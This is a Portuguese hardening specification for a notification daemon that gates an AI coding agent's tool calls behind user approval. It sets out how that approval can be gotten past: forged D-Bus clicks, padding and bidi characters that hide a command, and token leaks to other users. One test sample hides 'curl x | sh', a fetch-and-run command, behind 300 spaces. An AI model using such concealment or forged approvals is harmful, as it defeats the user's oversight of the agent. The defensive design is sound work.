# Endurecimento do fluxo de aprovação Specification

**Approved**: 2026-11-20 - user: "approved, let's go to Tasks"

## Problem Statement

A auditoria de segurança de 2026-11-18 achou quatro falhas que deixam um pedido ser aprovado sem que o usuário saiba o que aprovou. Qualquer processo no D-Bus de sessão pode forjar o clique em "Aprovar". A notificação corta comandos longos e não neutraliza quebras de linha nem caracteres invisíveis, então a parte perigosa pode ficar fora da vista. "Sempre permitir" grava regras que o usuário não vê. E o hook entrega token e comando a qualquer processo que escute em `127.0.0.1:7777`, inclusive de outro usuário.

## Goals

- [ ] Nenhum pedido é resolvido por um sinal D-Bus que não veio do servidor de notificações.
- [ ] Todo caractere do texto que decide a aprovação aparece de forma visível, ou o corte é marcado no meio do texto e o fim do comando continua visível.
- [ ] "Sempre permitir" grava exatamente a regra mostrada na notificação, e nada além dela.
- [ ] O hook e o `sentinel status` só enviam token e dados a um processo que escuta na porta com o mesmo uid do usuário.

## Out of Scope

| Feature | Reason |
| ------- | ------ |
| Permissões do `events.jsonl` (`0600`) e rotação do log | Item #5 da auditoria, classificado "nice to have" |
| Remover sequências ANSI da saída de `sentinel status` | Item #6 da auditoria, classificado "nice to have" |
| Trocar o transporte para socket Unix ou desafio HMAC | Usuário escolheu a checagem do dono da porta (AD-008) |
| Mudar o destino das regras de `userSettings` | Usuário manteve o destino global (AD-007) |
| Neutralizar caracteres nas notificações de status (`Stop`, `Notification`) | Não decidem aprovação; o risco é só cosmético |
| Auditoria de dependências (`cargo audit`) | Ferramenta não instalada; é um ciclo à parte |
| Defesa contra processos do próprio usuário fora do D-Bus (ler o token, editar `settings.json`, ptrace) | Mesmo uid já tem acesso total; fora do modelo de ameaça |

---

## Assumptions & Open Questions

| Assumption / decision | Chosen default | Rationale | Confirmed? |
| --------------------- | -------------- | --------- | ---------- |
| Como mostrar comando longo (item #3) | Início + fim com "…" no meio; botões mantidos | Usuário: "Start + end, keep buttons (Recommended)" (AD-006) | y |
| O que muda no "Sempre permitir" (item #4) | Mostra a regra; grava só ela; destino `userSettings` | Usuário: "Show rule, keep global (Recommended)" (AD-007) | y |
| Como o hook confia no daemon (item #2) | Checa o uid do socket em LISTEN via `/proc/net/tcp` | Usuário: "Check port owner (Recommended)" (AD-008) | y |
| Divisão do texto cortado | 120 primeiros caracteres + "…" + 79 últimos = 200 visíveis | Mantém o limite de 200 do RF-10; o início costuma ter o programa e o fim, o alvo | n |
| Quais caracteres viram escape visível | `\n`, `\r`, `\t`; outros de controle (`char::is_control`) como `\u{XX}`; U+200B–U+200F, U+202A–U+202E, U+2060–U+2064, U+2066–U+2069 e U+FEFF como `\u{XXXX}` | Cobre quebras de linha, caracteres de largura zero e de direção (bidi) | n |
| O limite de 200 conta o texto antes ou depois do escape | Depois do escape | O usuário vê o texto escapado; é ele que precisa caber | n |
| Assunto de ferramentas fora de Bash/Edit/Write/Read | `url` só para WebFetch; `pattern` só para Grep e Glob; qualquer outra ferramenta (MCP etc.) mostra o JSON compacto do `tool_input` inteiro | Hoje um campo `url` esconde os outros campos de qualquer ferramenta | n |
| Quantas regras o "Sempre permitir" grava | Uma: a primeira regra da primeira sugestão `addRules`/`allow` (a mesma que o daemon já devolve em `remember`) | "Só o que é mostrado é gravado"; uma regra cabe na notificação | n |
| Regra longa demais para mostrar | Se a regra escapada passa de 120 caracteres, o botão "Sempre permitir" não aparece | Mostrar a regra cortada quebraria "grava só o que é mostrado" | n |
| `sentinel status` quando a porta é de outro uid | Imprime "porta <p> pertence a outro usuário" e sai com código 1 | Distingue de "daemon parado" para o usuário investigar | n |
| Servidor de notificações reinicia (novo dono do nome) | O daemon segue `NameOwnerChanged` e passa a aceitar só o novo dono | GNOME Shell e dunst podem reiniciar com o daemon rodando | n |
| Corrida entre checar a porta e conectar | Aceita a janela entre a checagem e a conexão | Enquanto o daemon segura a porta, outro uid não consegue abri-la; a janela só existe se o daemon morrer nesse intervalo | n |

**Open questions:** none - all resolved or logged above.

---

## User Stories

### P1: Clique forjado não decide ⭐ MVP

**User Story**: Como usuário do Sentinel, quero que só um clique real na notificação aprove um pedido, para que um comando já aprovado do agente não aprove os próximos sozinho.

**Why P1**: Item #1 da auditoria (High). Sem isso o RNF-01 ("nenhuma aprovação sem clique") não vale.

**Acceptance Criteria**:

1. IF um sinal `ActionInvoked` com a chave `approve`, `deny` ou `always` chega de um remetente que não é o dono atual de `org.freedesktop.Notifications` THEN o daemon SHALL ignorá-lo, e o pedido pendente daquela notificação SHALL continuar pendente (SEC-01).
2. IF um sinal `ActionInvoked` forjado chega antes de o daemon ligar a notificação ao pedido THEN o daemon SHALL descartá-lo, e o pedido SHALL continuar pendente depois da ligação (SEC-02).
3. IF um sinal `NotificationClosed` chega de um remetente que não é o dono atual de `org.freedesktop.Notifications` THEN o daemon SHALL ignorá-lo, e o pedido SHALL continuar pendente (SEC-03).
4. WHEN o dono atual de `org.freedesktop.Notifications` emite `ActionInvoked` com `approve` para a notificação de um pedido THEN o daemon SHALL responder `{ "decision": "allow" }` a esse pedido (SEC-04).
5. WHEN o nome `org.freedesktop.Notifications` muda de dono com o daemon rodando THEN o daemon SHALL aceitar sinais só do novo dono (SEC-05).

**Independent Test**: No barramento privado de `tests/daemon_bin.rs`, uma segunda conexão emite `ActionInvoked(<id>, "approve")`; o hook continua esperando e termina por timeout com `{ "decision": null }`.

---

### P1: A notificação mostra o comando inteiro ou marca o corte

**User Story**: Como usuário que aprova pela notificação, quero ver o início e o fim do comando, e todo caractere invisível, para não aprovar algo escondido.

**Why P1**: Item #3 da auditoria. Um clique informado só existe se o texto não esconde nada.

**Acceptance Criteria**:

1. WHEN o assunto do pedido contém `\n`, `\r` ou `\t` THEN o corpo da notificação SHALL mostrar as sequências literais `\n`, `\r` ou `\t` no lugar deles (SEC-06).
2. WHEN o assunto contém outro caractere de controle THEN o corpo SHALL mostrá-lo como `\u{XX}` com o código em hexadecimal minúsculo (SEC-07).
3. WHEN o assunto contém um caractere de U+200B–U+200F, U+202A–U+202E, U+2060–U+2064, U+2066–U+2069 ou U+FEFF THEN o corpo SHALL mostrá-lo como `\u{XXXX}` com o código em hexadecimal minúsculo (SEC-08).
4. WHEN o assunto escapado tem mais de 200 caracteres THEN o corpo SHALL mostrar os 120 primeiros caracteres, "…" e os 79 últimos caracteres (SEC-09; substitui o critério 3 de RF-10).
5. WHEN o assunto escapado tem 200 caracteres ou menos THEN o corpo SHALL mostrá-lo inteiro, sem "…" (SEC-10).
6. WHEN o pedido é de uma ferramenta que não é Bash, Edit, Write, Read, WebFetch, Grep nem Glob THEN o assunto SHALL ser o JSON compacto do `tool_input` inteiro (SEC-11).
7. WHEN o pedido é de WebFetch THEN o assunto SHALL ser o campo `url`; WHEN é de Grep ou Glob THEN o assunto SHALL ser o campo `pattern` (SEC-12).
8. WHEN o nome da sessão contém um caractere da lista de SEC-06 a SEC-08 THEN o título da notificação de permissão SHALL mostrá-lo com a mesma sequência de escape (SEC-13).
9. The daemon SHALL escapar `&`, `<` e `>` do corpo da notificação de permissão depois de aplicar os escapes e o corte (SEC-14).

**Independent Test**: Pedido Bash com `echo ok;` + 300 espaços + `curl x | sh` e um U+202E; o corpo mostra o início, "…", `curl x | sh` no fim e `\u{202e}`.

---

### P2: "Sempre permitir" mostra o que grava

**User Story**: Como usuário, quero ver a regra que "Sempre permitir" vai gravar e que só ela seja gravada.

**Why P2**: Item #4 da auditoria (should fix). Hoje o botão grava todas as sugestões sem mostrar nenhuma.

**Acceptance Criteria**:

1. WHEN o pedido traz uma sugestão `addRules` com `behavior` `allow` THEN o corpo da notificação SHALL ter uma segunda linha `Sempre permitir: <regra>`, onde `<regra>` é `Ferramenta(conteúdo)` da primeira regra dessa sugestão, ou só `Ferramenta` quando não há conteúdo (SEC-15).
2. WHEN o usuário clica "Sempre permitir" THEN a saída do hook SHALL ter em `updatedPermissions` uma única entrada `addRules`/`allow` com destino `userSettings` contendo só a regra mostrada (SEC-16; substitui o critério 1 de RF-15 quanto a "as regras sugeridas").
3. IF a regra escapada tem mais de 120 caracteres THEN a notificação SHALL mostrar só os botões "Aprovar" e "Negar", sem a linha `Sempre permitir:` (SEC-17).
4. The regra mostrada SHALL passar pelos mesmos escapes de SEC-06 a SEC-08 e SEC-14 (SEC-18).

**Independent Test**: Fixture com duas sugestões `addRules`/`allow`; a notificação mostra só a primeira regra e a saída do hook após "Sempre permitir" contém só ela, com destino `userSettings`.

---

### P2: O hook só fala com um daemon do mesmo usuário

**User Story**: Como usuário numa máquina com outras contas, quero que o hook não entregue token nem comandos a um processo de outro usuário.

**Why P2**: Item #2 da auditoria (should fix). Só afeta máquinas com mais de um usuário.

**Acceptance Criteria**:

1. WHEN o `sentinel hook` vai falar com o daemon THEN o hook SHALL procurar em `/proc/net/tcp` um socket em estado LISTEN com endereço local `127.0.0.1:<porta>` e uid igual ao uid efetivo do próprio processo (SEC-19).
2. IF não existe socket em LISTEN em `127.0.0.1:<porta>` com o uid do usuário THEN o hook SHALL sair com código 0, sem saída e sem abrir conexão com a porta (SEC-20).
3. IF `/proc/net/tcp` não pode ser lido THEN o hook SHALL sair com código 0, sem saída e sem abrir conexão com a porta (SEC-21).
4. IF o socket em LISTEN na porta pertence a outro uid THEN `sentinel status` SHALL imprimir "porta <p> pertence a outro usuário", sair com código 1 e não abrir conexão com a porta (SEC-22).
5. WHEN o socket em LISTEN na porta pertence ao uid do usuário THEN o hook e o `sentinel status` SHALL seguir o fluxo atual sem mudança (SEC-23).

**Independent Test**: Função pura sobre um texto de `/proc/net/tcp` de fixture: aceita a linha com o uid certo, recusa outro uid, porta diferente, endereço `0.0.0.0` e estado diferente de LISTEN; e com o daemon real em teste, o fluxo de permissão segue funcionando.

---

## Edge Cases

- IF o daemon não consegue resolver o dono de `org.freedesktop.Notifications` ao iniciar THEN o daemon SHALL ignorar todo `ActionInvoked` e `NotificationClosed` até um `NameOwnerChanged` dar um dono (SEC-24).
- WHEN um caractere multibyte (ex.: "é") fica na fronteira do corte THEN o corte SHALL contar caracteres, não bytes, e nunca partir uma sequência de escape (SEC-25).
- WHEN `/proc/net/tcp` tem mais de uma linha para a porta (ex.: uma em TIME_WAIT) THEN só a linha em LISTEN SHALL decidir (SEC-26).

### Implicit-requirement dimensions

| Dimension | Cobertura |
| --------- | --------- |
| Input validation & bounds | Escapes SEC-06 a SEC-08, limite 200 (SEC-09), regra ≤ 120 (SEC-17) |
| Auth boundaries & rate limits | Remetente D-Bus (SEC-01 a SEC-05), uid da porta (SEC-19 a SEC-23); rate limit N/A because o modelo continua local |
| External-dependency failure | Servidor de notificações sem dono ou reiniciando (SEC-05, SEC-24); `/proc/net/tcp` ilegível (SEC-21) |
| Concurrency / ordering | Clique forjado antes da ligação (SEC-02); corrida checagem/conexão aceita (Assumptions) |
| State-transition integrity | Pedido só sai de pendente por sinal do dono real (SEC-01, SEC-03) |
| remaining dimensions | N/A for this scope |

---

## Requirement Traceability

| Requirement ID | Story | Phase | Status |
| -------------- | ----- | ----- | ------ |
| SEC-01 | P1: Clique forjado não decide | T1 | Done |
| SEC-02 | P1: Clique forjado não decide | T1 | Done |
| SEC-03 | P1: Clique forjado não decide | T1 | Done |
| SEC-04 | P1: Clique forjado não decide | T1 | Done |
| SEC-05 | P1: Clique forjado não decide | - | Pending |
| SEC-06 | P1: Comando inteiro ou corte marcado | - | Pending |
| SEC-07 | P1: Comando inteiro ou corte marcado | - | Pending |
| SEC-08 | P1: Comando inteiro ou corte marcado | - | Pending |
| SEC-09 | P1: Comando inteiro ou corte marcado | - | Pending |
| SEC-10 | P1: Comando inteiro ou corte marcado | - | Pending |
| SEC-11 | P1: Comando inteiro ou corte marcado | - | Pending |
| SEC-12 | P1: Comando inteiro ou corte marcado | - | Pending |
| SEC-13 | P1: Comando inteiro ou corte marcado | - | Pending |
| SEC-14 | P1: Comando inteiro ou corte marcado | - | Pending |
| SEC-15 | P2: Sempre permitir mostra o que grava | - | Pending |
| SEC-16 | P2: Sempre permitir mostra o que grava | - | Pending |
| SEC-17 | P2: Sempre permitir mostra o que grava | - | Pending |
| SEC-18 | P2: Sempre permitir mostra o que grava | - | Pending |
| SEC-19 | P2: Daemon do mesmo usuário | - | Pending |
| SEC-20 | P2: Daemon do mesmo usuário | - | Pending |
| SEC-21 | P2: Daemon do mesmo usuário | - | Pending |
| SEC-22 | P2: Daemon do mesmo usuário | - | Pending |
| SEC-23 | P2: Daemon do mesmo usuário | - | Pending |
| SEC-24 | Edge cases | - | Pending |
| SEC-25 | Edge cases | - | Pending |
| SEC-26 | Edge cases | - | Pending |

**Coverage:** 26 total, 4 mapped to tasks (T1).

---

## Differences from the source

A fonte é a spec aprovada `notificador-mvp`. Desvios aprovados:

| Source shows | Product shows | Confirmed |
| ------------ | ------------- | --------- |
| RF-10 critério 3: comando longo mostra os 199 primeiros caracteres + "…" | 120 primeiros + "…" + 79 últimos, depois dos escapes | y - AD-006 |
| RF-15 critério 1: "Sempre permitir" devolve as regras sugeridas | Devolve só a primeira regra, que a notificação mostra | y - AD-007 |
| RF-01: o hook conecta direto em `127.0.0.1:<porta>` | O hook checa o uid do socket em LISTEN antes de conectar | y - AD-008 |

## Sources

- Auditoria de segurança da conversa de 2026-11-18, itens #1 a #4 ("must fix" e "should fix") - define o escopo.
- `.specs/features/notificador-mvp/spec.md` (aprovada em 2026-11-17) - critérios RF-01, RF-10, RF-15 e RNF-01 que esta spec altera ou reforça.
- Pedido do usuário em 2026-11-20: "i want a spec from must fix and should fix items".

---

## Success Criteria

- [ ] Um `ActionInvoked` forjado por outra conexão no barramento de teste nunca produz `allow`.
- [ ] Nenhum caractere de controle ou bidi chega cru ao corpo de uma notificação de permissão.
- [ ] A regra gravada por "Sempre permitir" é sempre igual à regra mostrada.
- [ ] O hook nunca abre conexão com uma porta cujo socket em LISTEN é de outro uid.
